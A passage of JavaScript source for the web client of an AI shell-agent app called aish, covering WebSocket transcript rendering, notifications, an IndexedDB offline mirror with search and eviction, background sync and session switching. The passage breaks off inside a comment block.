/* aish web client: one WebSocket, dumb rendering.
 *
 * The server owns all state; on every (re)connect it sends hello + a full
 * transcript replay and this client just clears the DOM and re-renders.
 * Approval cards are keyed by request id so a later approval_resolved (live
 * or replayed) collapses them. Assistant answers render as markdown; command
 * output renders ANSI SGR colors. All text lands via textContent /
 * createTextNode — model output never reaches innerHTML. The one exception
 * is highlightFences(): hljs.highlight() escapes the source it's given
 * before wrapping tokens in spans, so it is the model's raw string, escaped
 * by hljs and never by us, that lands in innerHTML — see the comment there.
 */

"use strict";

const $ = (id) => document.getElementById(id);
const messagesEl = $("messages");

// ---- notifications -------------------------------------------------------
// Best-effort: fires only while the page is alive but unfocused (background
// tab, other app in front). True lock-screen push would need Web Push +
// VAPID server-side. On iOS this requires the installed (home-screen) app.
let swRegistration = null;
if ("serviceWorker" in navigator) {
  navigator.serviceWorker
    .register("sw.js")
    .then((registration) => { swRegistration = registration; })
    .catch(() => {});
}

let askedNotify = false;
let replaying = false;

function maybeRequestNotifyPermission() {
  // Called from a user gesture (task submit) — required on iOS.
  if (!("Notification" in window) || Notification.permission !== "default" || askedNotify) {
    return;
  }
  askedNotify = true;
  Notification.requestPermission().catch(() => {});
}

function notify(title, body) {
  if (replaying || document.hasFocus()) return;
  if (!("Notification" in window) || Notification.permission !== "granted") return;
  const options = {
    body: (body || "").slice(0, 140),
    tag: "aish", // coalesce: the newest state is the only one that matters
    icon: "icon-192.png",
    badge: "icon-192.png",
  };
  if (swRegistration) {
    swRegistration.showNotification(title, options).catch(() => {});
  } else {
    try { new Notification(title, options); } catch { /* unsupported */ }
  }
}

// ---- base path (subpath-mounted deploys) --------------------------------
// The app is normally served at "/", but a reverse proxy may mount it under a
// prefix (e.g. https://host/preview/ for a branch preview). Static assets and
// the manifest are already relative; these are the endpoints that were rooted
// at "/". Derive the mount point from the document's directory so ws + fetches
// stay same-origin under whatever prefix served index.html. Always "/"-bounded.
const BASE = location.pathname.replace(/[^/]*$/, "");

// ---- token (optional auth) ----------------------------------------------
const urlToken = new URLSearchParams(location.search).get("token");
if (urlToken) localStorage.setItem("aish-token", urlToken);
const token = localStorage.getItem("aish-token");

// [OPEN-NEW-START]
// `?new` opens a FRESH chat instead of resuming the last one — for a Home
// Screen icon, or a Shortcut, that should always start clean (a shared photo
// landing in its own chat rather than on top of yesterday's conversation).
//
// It is consumed ONCE, here, and stripped from the URL before anything else
// reads it. That is the whole load-bearing part: a launch parameter that
// survived in the address bar would open a new chat on every reload, every
// rev-mismatch reload the app performs on itself, and every relaunch of a PWA
// that restores its last URL — turning one intent into an endless drip of
// empty chats. Stripping it also means a RECONNECT (which re-reads nothing but
// still calls connect()) cannot re-trigger it.
//
// It beats `?session=` if both are somehow given, and suppresses the remembered
// session on this one load: resuming a chat we are about to leave would paint
// it for a moment and then switch, which reads as a glitch.
let openNewOnLoad = new URLSearchParams(location.search).has("new");
if (openNewOnLoad) {
  const url = new URL(location.href);
  url.searchParams.delete("new");
  history.replaceState(null, "", url.pathname + url.search + url.hash);
}
// [OPEN-NEW-END]

// The shareable URL carries a PUBLIC session id WITHOUT the .jsonl storage
// extension, so the link doesn't leak the file-based store — a move to a DB
// would only change these two functions (or push the mapping server-side).
// The wire protocol still uses the store name.
const publicSession = (name) => (name || "").replace(/\.jsonl$/, "");
const storeSession = (id) => (!id || id.endsWith(".jsonl") ? id : `${id}.jsonl`);

// ---- offline mirror (#165) ----------------------------------------------
// A local copy of the conversation archive, so the installed app opens and
// reads its history on a plane, on a foreign SIM, or with the server simply
// off. Three things make this cheap rather than a second implementation:
//
//   * rendering is already a pure function of an event array — onHello() +
//     onReplay() take exactly what the server sends, so a CACHED event array
//     replays through the identical code path with no offline-specific
//     renderer to drift;
//   * the server reconstructs any session's event stream straight off disk
//     (GET /offline/session), so syncing costs no session slot and no Agent;
//   * search ranking is deterministic tiers, not a model, so it ports to JS
//     and behaves the same offline as on.
//
// It doubles as a speed feature: the last session paints from IndexedDB before
// the socket is even open, and a sync that changes nothing costs one small
// request (ETag → 304) instead of re-downloading anything.
//
// Deliberately NOT offered offline: sending. Queuing prompts for later would
// dispatch an agent that runs shell commands at a moment nobody is watching,
// with the approval gate answered by a person who has moved on. Read-only is
// not a limitation here, it is the correct scope.

const OFFLINE_DB = "aish-offline";
const OFFLINE_DB_VERSION = 1;
// Aggressive mirror: everything that fits, newest first. Bulk command output is
// already capped server-side (OFFLINE_OUTPUT_CAP), which is what makes a whole
// archive fit in the space a handful of raw transcripts would take.
const OFFLINE_MAX_BYTES = 150 * 1024 * 1024;
const OFFLINE_MAX_SESSIONS = 200;
const OFFLINE_SEARCH_CHARS = 200000; // per-session searchable text kept for offline search

let offlineDbPromise = null;

// An IndexedDB open can hang FOREVER with no error and no `blocked` event: if a
// deleteDatabase is pending (another tab of this app tapped "Clear offline
// copies" while this one held a connection), a fresh open just queues behind it
// indefinitely. Unguarded, every offline read would await a promise that never
// settles — the first paint silently never happens and the app looks like it
// simply lost the feature. Time it out instead and degrade to online-only; the
// promise is not cached on failure, so the next attempt retries cleanly.
const OFFLINE_OPEN_TIMEOUT_MS = 8000;

function offlineOpen() {
  if (offlineDbPromise) return offlineDbPromise;
  offlineDbPromise = new Promise((resolve, reject) => {
    if (!self.indexedDB) { reject(new Error("no indexedDB")); return; }
    const timer = setTimeout(() => reject(new Error("indexedDB open timed out")),
                             OFFLINE_OPEN_TIMEOUT_MS);
    const settle = (fn) => (value) => { clearTimeout(timer); fn(value); };
    resolve = settle(resolve);
    reject = settle(reject);
    const request = indexedDB.open(OFFLINE_DB, OFFLINE_DB_VERSION);
    request.onupgradeneeded = () => {
      const db = request.result;
      // Metadata and bodies are separate stores on purpose: the session list
      // and the search index read ONLY metadata, so opening the sessions sheet
      // never deserializes megabytes of transcripts.
      if (!db.objectStoreNames.contains("meta")) db.createObjectStore("meta", { keyPath: "name" });
      if (!db.objectStoreNames.contains("events")) db.createObjectStore("events", { keyPath: "name" });
      if (!db.objectStoreNames.contains("kv")) db.createObjectStore("kv", { keyPath: "k" });
    };
    request.onsuccess = () => {
      const db = request.result;
      // The other half of the deadlock: if ANOTHER tab clears offline data,
      // step aside instead of blocking its delete forever. Dropping the cached
      // promise means the next read reopens on the rebuilt database.
      db.onversionchange = () => { db.close(); offlineDbPromise = null; };
      resolve(db);
    };
    request.onerror = () => reject(request.error);
    request.onblocked = () => reject(new Error("indexedDB blocked"));
  }).catch((err) => {
    offlineDbPromise = null; // a private-mode / quota refusal may succeed later
    throw err;
  });
  return offlineDbPromise;
}

function idbRun(store, mode, fn) {
  return offlineOpen().then(
    (db) =>
      new Promise((resolve, reject) => {
        const tx = db.transaction(store, mode);
        const result = fn(tx.objectStore(store));
        tx.oncomplete = () => resolve(result && result.__req ? result.__req.result : result);
        tx.onerror = () => reject(tx.error);
        tx.onabort = () => reject(tx.error);
      })
  );
}

const idbGet = (store, key) => idbRun(store, "readonly", (s) => ({ __req: s.get(key) }));
const idbAll = (store) => idbRun(store, "readonly", (s) => ({ __req: s.getAll() }));
const idbPut = (store, value) => idbRun(store, "readwrite", (s) => { s.put(value); });
const idbDel = (store, key) => idbRun(store, "readwrite", (s) => { s.delete(key); });

// Every offline read is best-effort: a browser in private mode, a denied quota
// or a corrupt database must degrade to "online only", never to a broken app.
const offlineSafe = (promise, fallback = null) => promise.catch(() => fallback);

// ---- offline: what a cached session looks like ---------------------------
// meta:   { name, title, snippet, ts, origin, pinned, openedAt, syncedAt,
//           total, sig, bytes, text }
// events: { name, events: [...] }   ← replayed verbatim through onReplay()

// [OFFLINE-INDEX-START]
// One message as WORDS — session.py's `plain_text`. Markdown is formatting: a
// link becomes its label (the href is machinery), `**` and backticks go, single
// `*`/`_` stay because they live inside identifiers far more often than they
// mean italics.
function offlinePlainText(content) {
  return (content || "")
    .split("\n")
    .map((line) => line.replace(/^\s{0,3}(?:[-*+]\s+|\d+[.)]\s+|#{1,6}\s+|>\s?)+/, ""))
    .join("\n")
    .replace(/!\[([^\]]*)\]\([^)]*\)/g, "$1")
    .replace(/\[([^\]]+)\]\([^)]*\)/g, "$1")
    .replace(/\*\*|`/g, "");
}

function offlineSearchText(events) {
  // Only what a person would search FOR: their own words and aish's answers.
  // Command output is noise in a search index (and the bulk of the bytes).
  // Server half in `visible_messages` (session.py) — same rule, one meaning.
  const parts = [];
  for (const event of events || []) {
    if (event.type === "user" && event.text) parts.push(offlinePlainText(event.text));
    else if (event.type === "done" && event.result) parts.push(offlinePlainText(event.result));
    else if (event.type === "history") {
      // The flat blob a log too old to reconstruct falls back to: raw records,
      // tool results included, so the roles have to be filtered HERE (#266).
      for (const m of event.messages || []) {
        if (m.content && (m.role === "user" || m.role === "assistant")) {
          parts.push(offlinePlainText(m.content));
        }
      }
    }
  }
  // In the case it was WRITTEN in: a row now quotes the line it matched on, and
  // an answer rendered in lower case would be the search's machinery on screen.
  // Matching lower-cases it where it compares. Metas written before this hold
  // the old lower-cased text; they still rank, and heal on their next sync.
  // " · " and not a newline: it survives the whitespace flatten an excerpt does,
  // so a quoted match never reads as one sentence spoken by nobody — and a
  // phrase cannot match across the gap between a question and its answer.
  return parts.join(" · ").slice(0, OFFLINE_SEARCH_CHARS);
}
// [OFFLINE-INDEX-END]

async function offlineSave(name, payload, events) {
  const text = offlineSearchText(events);
  const meta = {
    name,
    title: payload.title || "",
    snippet: payload.snippet || "",
    ts: payload.ts || Date.now() / 1000,
    out: payload.out || 0, // last OUTPUT; 0 = fall back to `ts` (#203)
    silent: Boolean(payload.silent), // the server's silent-monitor-run fact (#5 S4)
    origin: payload.origin || "user",
    pinned: Boolean(payload.pinned),
    openedAt: payload.openedAt || 0,
    syncedAt: Date.now(),
    total: payload.total || events.length,
    sig: payload.sig || "",
    // Approximate, and that is fine — it decides eviction order, not correctness.
    bytes: JSON.stringify(events).length + text.length,
    text,
  };
  await idbPut("events", { name, events });
  await idbPut("meta", meta);
  return meta;
}

async function offlineLoad(name) {
  const [meta, body] = await Promise.all([
    offlineSafe(idbGet("meta", name)),
    offlineSafe(idbGet("events", name)),
  ]);
  if (!meta || !body) return null;
  return { meta, events: body.events || [] };
}

async function offlineList() {
  return (await offlineSafe(idbAll("meta"), [])) || [];
}

// [OFFLINE-EVICT-START]
// Which cached sessions to drop when over budget, lowest value first.
// Priority, highest to lowest: explicitly pinned ("Available offline" — the
// user's promise to themselves that a reference chat is always there), then the
// session on screen, then most-recently-opened-on-this-device, then
// most-recently-active anywhere (which is what makes a chat started on the
// laptop readable on the phone without opening it first).
function offlineEvictionOrder(metas, current) {
  const value = (m) => Math.max(m.openedAt || 0, (m.ts || 0) * 1000);
  return metas
    .filter((m) => !m.pinned && m.name !== current)
    .sort((a, b) => value(a) - value(b)); // oldest-value first = evict first
}

function offlineOverBudget(metas, maxBytes, maxSessions) {
  const bytes = metas.reduce((sum, m) => sum + (m.bytes || 0), 0);
  return bytes > maxBytes || metas.length > maxSessions;
}

// Returns the names to delete, in order, to get back under budget. Pinned
// sessions are counted against the budget but never returned — a mirror that
// silently dropped what you pinned would be worse than one that ran over.
function offlinePlanEviction(metas, current, maxBytes, maxSessions) {
  const doomed = offlineEvictionOrder(metas, current);
  const keep = new Map(metas.map((m) => [m.name, m]));
  const evict = [];
  for (const meta of doomed) {
    if (!offlineOverBudget([...keep.values()], maxBytes, maxSessions)) break;
    keep.delete(meta.name);
    evict.push(meta.name);
  }
  return evict;
}
// [OFFLINE-EVICT-END]

async function offlineEnforceBudget(current) {
  const metas = await offlineList();
  const evict = offlinePlanEviction(metas, current, OFFLINE_MAX_BYTES, OFFLINE_MAX_SESSIONS);
  for (const name of evict) {
    await offlineSafe(idbDel("events", name));
    await offlineSafe(idbDel("meta", name));
  }
  return evict.length;
}

// [OFFLINE-SEARCH-START]
// Offline port of SessionLog.rank (session.py) — same tiers, same order, so a
// search offline ranks like the same search online. Tiers 5..2 are exact ports;
// tier 1's fuzzy match approximates difflib's SequenceMatcher with an
// LCS ratio, which agrees with it for the typo-shaped cases it exists to catch.
const OFFLINE_FUZZY_THRESHOLD = 0.55;  // whole query vs whole title
const OFFLINE_FUZZY_WORD_CUTOFF = 0.75; // single query word vs single session word
const OFFLINE_FUZZY_LEN_SLACK = 1;      // a typo keeps a word's length (#266)
const OFFLINE_CLOSEST_MAX = 10;         // rows the "closest chats" fallback shows
const OFFLINE_PUNCT_RE = /^[.,;:!?()[\]{}<>'"`]+|[.,;:!?()[\]{}<>'"`]+$/g;

function lcsRatio(a, b) {
  if (!a.length || !b.length) return 0;
  // Rolling single row: query words and titles are short, and this runs per
  // candidate per keystroke.
  let prev = new Array(b.length + 1).fill(0);
  for (let i = 1; i <= a.length; i += 1) {
    const row = new Array(b.length + 1).fill(0);
    for (let j = 1; j <= b.length; j += 1) {
      row[j] = a[i - 1] === b[j - 1] ? prev[j - 1] + 1 : Math.max(prev[j], row[j - 1]);
    }
    prev = row;
  }
  return (2 * prev[b.length]) / (a.length + b.length);
}

// One flattened line of context around the first query-word hit, or "" when the
// chat holds none of them (a title or model match, or a closest-chats row) —
// SessionLog._snippet / _match_row. A search row whose preview is the chat's
// LAST message says nothing about why the chat is in the list, which on screen
// is indistinguishable from the search being wrong (#266).
const OFFLINE_SNIPPET_CHARS = 90;
const OFFLINE_SNIPPET_LEAD = 15; // a rail row is one truncated line (#266)

function offlineMatchSnippet(text, words) {
  const flat = (text || "").split(/\s+/).filter(Boolean).join(" ");
  const flatCf = flat.toLowerCase();
  let pos = -1;
  for (const word of words) {
    const at = flatCf.indexOf(word);
    if (at >= 0 && (pos < 0 || at < pos)) pos = at;
  }
  if (pos < 0) return "";
  let start = Math.max(0, pos - OFFLINE_SNIPPET_LEAD);
  if (start) {
    const space = flat.indexOf(" ", start);
    if (space >= 0 && space < pos) start = space + 1;
  }
  const end = Math.min(flat.length, start + OFFLINE_SNIPPET_CHARS);
  return (start > 0 ? "…" : "") + flat.slice(start, end) + (end < flat.length ? "…" : "");
}

// The line to show under one row's title — SessionLog._match_row. Quote only
// what the row is NOT already showing: a hit inside the chat's own name is on
// screen already, so when the name is the opening of the conversation only a hit
// past it earns a line, and a sole mention there leaves the preview alone.
function offlineMatchLine(meta, words) {
  let text = meta.text || "";
  const title = (meta.title || "").replace(/…+$/, "");
  if (title && text.startsWith(title)) {
    text = text.slice(title.length);
    if (text.startsWith(" · ")) text = text.slice(3);
  }
  return offlineMatchSnippet(text, words);
}

// The ranked rows alone, for callers with nowhere to say how they were found —
// SessionLog.rank.
function offlineRank(metas, query) {
  return offlineRanked(metas, query).sessions;
}

// The ranked rows AND what kind of answer they are: `approximate` means nothing
// matched literally, so the rows will not contain the query and the list has to
// say so — SessionLog.ranked.
function offlineRanked(metas, query) {
  const queryCf = query.split(/\s+/).filter(Boolean).join(" ").toLowerCase();
  const words = queryCf ? queryCf.split(" ") : [];
  if (!words.length) {
    return {
      sessions: metas.slice().sort((a, b) => (b.ts || 0) - (a.ts || 0)),
      approximate: false,
      words,
    };
  }
  const scored = [];
  for (const meta of metas) {
    const titleCf = (meta.title || "").toLowerCase();
    const contentCf = (meta.text || "").toLowerCase();
    let score;
    if (titleCf === queryCf) score = 5;
    else if (titleCf.includes(queryCf)) score = 4;
    else if (contentCf.includes(queryCf)) score = 3;
    else if (words.every((w) => contentCf.includes(w))) score = 2;
    else continue;
    scored.push({ score, meta });
  }
  // Nothing you typed is in any chat — a different question, answered
  // separately, and only then (#266). Mixed into a search that worked, the
  // approximate tier was most of what came back.
  if (!scored.length) {
    return { sessions: offlineClosest(metas, queryCf, words), approximate: true, words };
  }
  // Newest-first within a tier, matching the server (whose input is already
  // recency-ordered and whose sort is stable).
  scored.sort((a, b) => b.score - a.score || (b.meta.ts || 0) - (a.meta.ts || 0));
  return { sessions: scored.map((s) => s.meta), approximate: false, words };
}

// The chats nearest a query nothing matched, closest first and capped —
// SessionLog._closest.
function offlineClosest(metas, queryCf, words) {
  const scored = [];
  for (const meta of metas) {
    const ratio = offlineCloseness(meta, queryCf, words);
    if (ratio !== null) scored.push({ ratio, meta });
  }
  scored.sort((a, b) => b.ratio - a.ratio || (b.meta.ts || 0) - (a.meta.ts || 0));
  return scored.slice(0, OFFLINE_CLOSEST_MAX).map((s) => s.meta);
}

// How near one chat is, or null for "not near at all". Every query word needs a
// near word of ITS OWN LENGTH: without that guard 0.75 is a length artifact —
// "tel" scores it against "tefal" — and every chat holds some short word.
function offlineCloseness(meta, queryCf, words) {
  const titleCf = (meta.title || "").toLowerCase();
  const vocab = new Set(
    (meta.text || "").toLowerCase()
      .split(/\s+/).map((w) => w.replace(OFFLINE_PUNCT_RE, "")).filter(Boolean)
  );
  let weakest = 1;
  for (const word of words) {
    let best = 0;
    for (const candidate of vocab) {
      if (Math.abs(candidate.length - word.length) > OFFLINE_FUZZY_LEN_SLACK) continue;
      const ratio = lcsRatio(word, candidate);
      if (ratio > best) best = ratio;
    }
    if (best < OFFLINE_FUZZY_WORD_CUTOFF) {
      const title = lcsRatio(queryCf, titleCf);
      return title >= OFFLINE_FUZZY_THRESHOLD ? title : null;
    }
    if (best < weakest) weakest = best;
  }
  return weakest;
}
// [OFFLINE-SEARCH-END]

// ---- offline: connectivity ----------------------------------------------
// "Offline" here means OUR server is unreachable, which is not the same as
// navigator.onLine (a hotel wifi with no route home is "online"). The socket is
// the ground truth; navigator.onLine only ever accelerates the conclusion.
let offlineMode = false;

function setOfflineMode(value) {
  if (offlineMode === value) return;
  offlineMode = value;
  document.body.classList.toggle("offline", value);
  const bar = $("offlinebar");
  if (bar) bar.hidden = !value;
  // One bar, not two: the offline bar says everything "reconnecting…" did and
  // adds what still works, and it carries the same tap-to-retry. Retries keep
  // running underneath either way.
  if (value) $("connbar").hidden = true;
  if (!value) offlineSyncSoon(0);
}

// ---- offline: background sync -------------------------------------------
// One pass = fetch the catalogue, then fetch each session that changed, newest
// first, one at a time. It is resumable by construction rather than by
// bookkeeping: each session commits atomically, and the next pass recomputes
// what is missing from the same timestamp comparison — so a sync interrupted by
// a tunnel picks up exactly where it stopped, with no partial state to repair.

const OFFLINE_SYNC_IDLE_MS = 5 * 60 * 1000; // periodic catch-up while connected
const OFFLINE_SYNC_AFTER_DONE_MS = 15 * 1000; // debounce after a finished turn
const FIRST_PAINT_GRACE_MS = 250; // let a fast LAN replay win the first paint outright
const OFFLINE_SYNC_GAP_MS = 40;             // breathing room between sessions

let offlineSyncing = false;
let offlineSyncTimer = null;
let offlinePersistAsked = false;
const offlineMeta = new Map(); // name -> cached meta, for badges and lookups

function offlineUrl(path, params) {
  const url = new URL(BASE + path, location.href);
  for (const [key, value] of Object.entries(params || {})) {
    if (value !== undefined && value !== null && value !== "") url.searchParams.set(key, value);
  }
  if (token) url.searchParams.set("token", token);
  return url.toString();
}

// Opening a chat is the strongest signal that it matters to this device — it
// outranks recency in the eviction order (offlineEvictionOrder).
async function offlineTouch(name) {
  const meta = await offlineSafe(idbGet("meta", name));
  if (!meta) return;
  meta.openedAt = Date.now();
  await offlineSafe(idbPut("meta", meta));
  offlineMeta.set(name, meta);
}

async function offlineRefreshMetaMap() {
  offlineMeta.clear();
  for (const meta of await offlineList()) offlineMeta.set(meta.name, meta);
}

// [MIRROR-FORGET-START]
// Dropping this device's copy of a chat that is gone from the server. ONE
// function, because there are two ways to learn it — the sync notices the
// catalogue no longer lists it, and the socket says so outright
// (`session_deleted`, `no_such_session`) — and a chat half-forgotten by one of
// them is a ghost the other never gets to clean up.
async function offlineForget(name) {
  if (!name) return;
  await offlineSafe(idbDel("events", name));
  await offlineSafe(idbDel("meta", name));
  offlineMeta.delete(name);
}

// PURE: the cached chats the server's catalogue no longer lists.
//
// GONE IS GONE, pin included. A pin means "keep this copy for me" against
// EVICTION — the budget sweep that gives up chats to stay under quota — and it
// was read here as "keep it even if the chat no longer exists", which is not a
// promise anyone made: the delete confirmation says in as many words that the
// copy on your devices goes too. What it bought instead was a row no sync could
// ever remove.
function mirrorOrphans(cached, serverNames) {
  return Array.from(cached.keys()).filter((name) => !serverNames.has(name));
}
// [MIRROR-FORGET-END]

async function offlineFetchSession(name, local) {
  // since/sig ask for a delta; the ETag asks for nothing at all. Both are
  // values the server minted — the client stores them opaquely and echoes them,
  // so there is no protocol detail to get wrong on this side.
  const url = offlineUrl("offline/session", {
    session: name,
    since: local?.total || "",
    sig: local?.sig || "",
  });
  const headers = local?.etag ? { "If-None-Match": local.etag } : {};
  const response = await fetch(url, { headers, cache: "no-store" });
  if (response.status === 304) return "unchanged";
  if (!response.ok) throw new Error(`offline sync ${response.status}`);
  const payload = await response.json();
  const previous = payload.base > 0 ? (await offlineLoad(name))?.events || [] : [];
  // base > 0 means the server verified our prefix, so appending is safe;
  // base === 0 means it did not, and the full stream replaces what we had.
  const events =
    payload.base > 0 ? previous.slice(0, payload.base).concat(payload.events) : payload.events;
  const meta = await offlineSave(name, {
    ...payload,
    // The ledger's answer, so a chat pinned on another device gets its flag
    // the moment this one mirrors it — and eviction respects it ([PIN-SYNC]).
    pinned: pinnedFor(name, local?.pinned),
    openedAt: local?.openedAt,
  }, events);
  meta.etag = response.headers.get("etag") || "";
  await idbPut("meta", meta);
  offlineMeta.set(name, meta);
  return "updated";
}

async function offlineSyncOnce() {
  if (offlineSyncing || offlineMode) return;
  offlineSyncing = true;
  try {
    const response = await fetch(offlineUrl("offline/index"), { cache: "no-store" });
    if (!response.ok) return; // 403 (bad token) or a server mid-restart: try later
    const index = await response.json();
    await offlineRefreshMetaMap();
    const server = new Map(index.sessions.map((s) => [s.name, s]));

    // A session deleted on the server is dropped locally too — a mirror that
    // resurrects deleted chats is a surprise, not a feature ([MIRROR-FORGET]).
    for (const name of mirrorOrphans(offlineMeta, server)) await offlineForget(name);

    // The catalogue is newest-first, so a sync cut short by a dying connection
    // has still fetched the sessions most likely to be wanted.
    for (const info of index.sessions) {
      if (offlineMode) break;
      // The chat on screen is the one you least need mirrored right now, and
      // the one whose refetch costs the most (its mtime moves every turn, so
      // it re-syncs on every pass — a full server-side re-parse plus an
      // IndexedDB rewrite that grows with the chat). It catches up when the
      // app goes hidden (see visibilitychange), which is when the mirror is
      // actually about to be needed.
      if (info.name === currentSession && document.visibilityState === "visible") continue;
      const local = offlineMeta.get(info.name);
      // Second-resolution mtimes: only refetch on a strictly newer stamp, or
      // the current session would be refetched on every single pass.
      // …unless the silent fact differs (#5 S4): a meta mirrored before the
      // server stated it would otherwise paint that chat into "Needs you" from
      // the cache for ever, since its log never changes again.
      if (local && local.ts >= info.ts && local.total
        && Boolean(local.silent) === Boolean(info.silent)) continue;
      try {
        await offlineFetchSession(info.name, local);
      } catch {
        return; // network died mid-pass; the next pass resumes from here
      }
      await new Promise((resolve) => setTimeout(resolve, OFFLINE_SYNC_GAP_MS));
    }
    await offlineEnforceBudget(currentSession);
    await offlineRefreshMetaMap();
    if (!offlinePersistAsked && navigator.storage?.persist) {
      // Ask ONCE, after there is something worth keeping: persistent storage
      // exempts the mirror from the browser's eviction-under-pressure sweep.
      offlinePersistAsked = true;
      navigator.storage.persist().catch(() => {});
    }
  } catch { /* offline or blocked — the next trigger retries */ }
  finally {
    offlineSyncing = false;
  }
}

function offlineSyncSoon(delay = 1500) {
  clearTimeout(offlineSyncTimer);
  offlineSyncTimer = setTimeout(() => {
    offlineSyncOnce().finally(() => offlineSyncSoon(OFFLINE_SYNC_IDLE_MS));
  }, delay);
}

// ---- offline: reading a cached session ----------------------------------
let offlineViewing = false; // the transcript on screen came from the mirror
let serverPainted = false;  // an authoritative replay has landed — don't overpaint it

// [SESSION-ENTER-START]
// "The view is now chat X" has ONE owner, and this is it (#181 phase 2).
//
// Four paths reach that transition — a server hello, a mirror read with no
// socket, the boot paint from IndexedDB, and the speculative paint of a
// prefetched swipe — and each used to hand-roll its own subset of the same
// coupled facts. The subsets DIVERGED, which is the defect this fence exists to
// make impossible: the boot paint never reset the view fingerprint and never
// remembered where it landed, an unguarded localStorage write mid-hello could
// abort the whole rest of the hello in private mode (no workspace, no busy
// state, no boot-loader hide), and during any switch there was a window where
// the identity, the title, the URL and the DOM each named a different chat.
//
// So every coupled write happens HERE, in one fixed total order, on every path:
//
//   1. stash the outgoing view — before identity moves, since that DOM belongs
//      to the chat being left
//   2. reset the view fingerprint, IFF the name actually changes
//   3. identity (currentSession)
//   4. provenance (offlineViewing: is what we are about to paint authoritative)
//   5. title
//   6. persistence, GUARDED
//   7. the URL
//   8. the mirror's MRU stamp and the offline-pin toggle, which both follow
//      whatever chat is on screen
//
// A caller can no longer FORGET one of these — it can only call the owner. What
// legitimately differs rides in `opts`: `source` (who is painting, which is
// what decides whether the paint is authoritative), `title` (omit to leave the
// header alone), `stash` (only a hello leaves behind a settled view worth
// keeping).
//
// The fingerprint rule is load-bearing in BOTH directions. Reset it on a real
// change, or a cross-session fingerprint collision could keep the wrong DOM;
// do NOT reset it when the name is unchanged, because a prefetched swipe moves
// identity ahead of the hello ON PURPOSE — that later hello then reads as "same
// session" and its replay lands as a no-op instead of rendering a second time.
//
// One deliberate behaviour change came with the consolidation: the boot paint
// now writes `aish-session` and resets the fingerprint like everyone else. The
// key follows what is actually on screen — which the URL already did through
// deepLinkSession, and connect() prefers the URL anyway — so this closes a
// divergence rather than opening one.
let currentSession = null;

// The URL always names the viewed session (shareable, and it identifies the
// log for debugging), alongside the token and any #console hash. replaceState
// so it doesn't spam browser history.
//
// It is also what connect() reads to decide where to reconnect, and the URL
// WINS over the last-session key — so a session opened from the mirror must
// update it too. Without that, reading an old chat offline and then regaining
// signal would yank you back to whatever chat the last hello had pinned here.
function deepLinkSession(name) {
  const url = new URL(location.href);
  const pub = publicSession(name);
  if (url.searchParams.get("session") === pub) return;
  url.searchParams.set("session", pub);
  history.replaceState(null, "", url.pathname + url.search + url.hash);
}

function enterSession(name, { source = "hello", title, stash = false } = {}) {
  if (stash) stashCurrentView();
  // A switch must never let the outgoing chat's fingerprint "noop" the incoming
  // replay; an unchanged name must never lose the one the prefetch just painted.
  if (name !== currentSession) { viewFp = ""; viewDirty = true; }
  // A backfill in flight belongs to the chat being LEFT ([BACKFILL]): its
  // reading position must not be applied to the one arriving.
  if (name !== currentSession) { backfillFromBottom = -1; endBackfill(); }
  // Busy is a fact about ONE chat, stated by that chat's hello (#407). It goes
  // with the chat being left — after the stash above, which reads it — so a
  // warm paint that lands before the new chat's hello cannot read the old
  // chat's turn as this one's and build a live card for it.
  if (name !== currentSession) setBusy(false);
  // So is the context meter ([CTX-METER]): the incoming chat's replay sets it.
  if (name !== currentSession) setCtxFill(null);
  // …and so is its objective ([OBJECTIVE-STRIP]): the incoming chat's own
  // `objective` event repaints the strip.
  if (name !== currentSession) clearObjective();
  // …and so is the card an after-turn result joins (§3.18): a warm paint of
  // the incoming chat runs no finishTrace, so without this a result for it
  // would land on the LEFT chat's stashed card (found in delivery review).
  if (name !== currentSession) lastFinishedTrace = null;
  currentSession = name;
  // Only the mirror paints a truncated copy, and only an unstashable view may
  // come from one — so provenance is a property of the SOURCE, not a flag each
  // path remembers to set (the boot paint never did, so its DOM was stashable
  // and reusable as if it had come off the socket).
  offlineViewing = source === "mirror" || source === "boot";
  if (title !== undefined) setTitle(title);
  try {
    localStorage.setItem("aish-session", name); // where a reconnect returns
  } catch { /* private mode: the chat is entered, just not remembered */ }
  deepLinkSession(name);
  markSeen(name);        // "the view is now X" IS "this device has seen X" ([SEEN])
  offlineTouch(name);    // MRU input to the mirror's eviction order
  refreshOfflinePinUi(); // the toggle belongs to the chat now on screen
  refreshRailCurrent();  // and so does the rail's "you are here" mark
}
// [SESSION-ENTER-END]

async function openCachedSession(name) {
  const cached = await offlineLoad(name);
  if (!cached) {
    showToast("that chat isn't available offline");
    return false;
  }
  enterSession(name, { source: "mirror", title: cached.meta.title || "aish" });
  onReplay({ events: cached.events, truncated: false });
  return true;
}

// Switching chats: the socket when there is one, the mirror when there isn't.
//
// LEAVING IS A LOCAL ACT, and that is the whole rule here. This used to send
// "switch me" and then, on anything but a warm-peek hit, do NOTHING until the
// server answered — no transcript, no title, no URL. The rail would slide away
// over the chat you had just left and leave it sitting there for the whole
// round trip, which on a slow link is indistinguishable from a tap that never
// registered: you tap again, or you start typing into a chat you believe you
// have already left. So every path below leaves immediately and paints the best
// copy this device can reach; the server's replay is a CORRECTION, never the
// first sign that the tap was heard.
function resumeSession(name) {
  if (ws && ws.readyState === WebSocket.OPEN) {
    if (!send({ type: "resume", path: name })) return;
    // A warm peek paints the landing NOW instead of leaving the chat you are
    // leaving on screen for the whole round trip. Identity moves BEFORE the
    // hello on purpose — [SESSION-ENTER] preserves that — so the hello reads as
    // "same session" and its authoritative replay no-ops on the matching
    // fingerprint; a stale peek just misses and rebuilds.
    const pre = freshPrefetch(name);
    if (pre) {
      enterSession(name, { source: "prefetch", title: knownTitle(name) });
      onReplay({ events: pre.events, truncated: pre.truncated, total: pre.total });
      return;
    }
    // Nothing warm in memory — only the two most recent chats are ever pre-warmed,
    // so this is the COMMON case for anything further down the rail. Leave the
    // outgoing chat anyway and let [PENDING-VIEW] find something to paint.
    enterSession(name, { source: "pending", title: knownTitle(name) });
    awaitPaint(name);
    return;
  }
  openCachedSession(name);
}

// [PENDING-VIEW-START]
// The transcript is BETWEEN chats: the tap has been honoured (identity, title
// and URL already name the chat you asked for) and nothing has painted it yet.
//
// Three things end that state, and the order is the point. The offline mirror
// this device already holds is tried FIRST — it holds nearly every chat, and
// until now it was consulted only when the socket was down, so on the one
// connection where it would help most (up, but slow) it sat unused. Then the
// server's authoritative replay, which lands through onReplay like any other
// and corrects whatever the mirror showed. Failing both, a placeholder that
// says what is happening — because the honest answer "still fetching this" is
// worth far more to a reader than the previous conversation left on screen
// pretending to be the new one.
